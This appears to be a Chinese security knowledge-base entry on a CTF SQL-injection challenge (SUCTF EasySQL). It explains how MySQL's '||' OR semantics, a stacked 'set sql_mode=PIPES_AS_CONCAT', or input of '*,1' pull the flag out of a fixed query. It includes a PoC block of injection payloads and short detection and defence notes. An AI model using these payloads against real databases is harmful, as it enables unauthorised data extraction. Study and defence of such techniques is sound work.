---
id: web-generic-sqli-double-pipe-or-concat-flag-extraction
title: 固定查询「select 输入 || flag from flag」：利用 || 的 OR 语义与 PIPES_AS_CONCAT 取回 flag
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-double-pipe-or-concat-fixed-query-bypass
aliases:
- SUCTF EasySQL
- PIPES_AS_CONCAT
- 双竖线 或运算 flag
- select *,1 || flag
tags:
- sqli
- mysql
- pipe-concat
- sql-mode
- ctf
- filter-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V760
  verified_at: '2026-11-14T14:05:29+08:00'
  notes: 已对照原文与图23-27核对：show databases/tables、PIPES_AS_CONCAT后回显1+flag（图26）、*,1展开全列回显flag（图27）、MySQL默认||为OR语义均一致；已修正过滤关键字表述为from（原文仅述from进黑名单）。未验证点：未复现原题环境；“select输入||flag from flag”为原文经输出推断的结构；dedup候选均related非同链；原文无组件版本，未设affected_versions。
---

## 一句话结论

当应用把输入拼进 `select <输入> || flag from flag` 这类把 flag 与输入做 `||` 运算的固定查询，且过滤了 from 等关键字时，可利用 MySQL `||` 默认是逻辑 OR 的语义（任意真值使结果恒为 1）绕过判断，或用堆叠 `set sql_mode=PIPES_AS_CONCAT` 把 `||` 改成字符串连接、或输入 `*,1` 让联合结果带出全部列，从而读出 flag。

## 原理

- MySQL 默认 `||` 等价于 `OR`：`select 1 || flag from flag` 返回布尔 1，可用于判断注入存在但拿不到 flag 值。
- `PIPES_AS_CONCAT` 模式下 `||` 变为字符串连接符：`select 1 || flag from flag` 返回 "1"+flag，直接把 flag 拼出来。
- 堆叠查询可执行 `set sql_mode=PIPES_AS_CONCAT;` 改变后续语句的语义（同一连接内生效）。
- 另一路：输入 `*,1` 构造 `select *,1 || flag from flag`，`*` 展开表全部列，flag 作为其中一列回显。

## 触发条件

- MySQL/MariaDB，后端允许堆叠查询（用于 set sql_mode）。
- 注入点位于 select 表达式位置，固定查询随输入拼接 `|| flag from <table>`。
- 过滤了 from 等关键字（本例查列名时 `from` 被黑，无法直接 union 查 information_schema），但不能阻止 `||` 运算或堆叠 set。

## 利用步骤

1. 输入 `1;show databases;#`、`1;show tables;#` 确认堆叠可用与库表。
2. 解法一：`1;set sql_mode=PIPES_AS_CONCAT;select 1` → 结果变为 `1<flag>` 字符串，读取 flag。
3. 解法二：输入 `*,1` → `select *,1 || flag from flag`，返回数组含 flag 列。

## PoC

```text
1;show databases;#
1;show tables;#
1;set sql_mode=PIPES_AS_CONCAT;select 1
*,1
```

## 变体与关联

- 变体：过滤 from 时用 `TABLE <表>`、反引号/注释拆分、大小写与空白替代；`||` 语义也可用于盲注判断。
- 关联：[[web-generic-sqli-stacked-query-statement-chaining]]、[[web-generic-sqli-mysql-clause-position-injection-matrix]]。

## 检测与防御

- 检测：输入中出现 `||`、`sql_mode`、`PIPES_AS_CONCAT`、`*` 等特征；堆叠执行。
- 防御：参数化查询、禁用多语句、限制 sql_mode 修改、WAF 拦截。
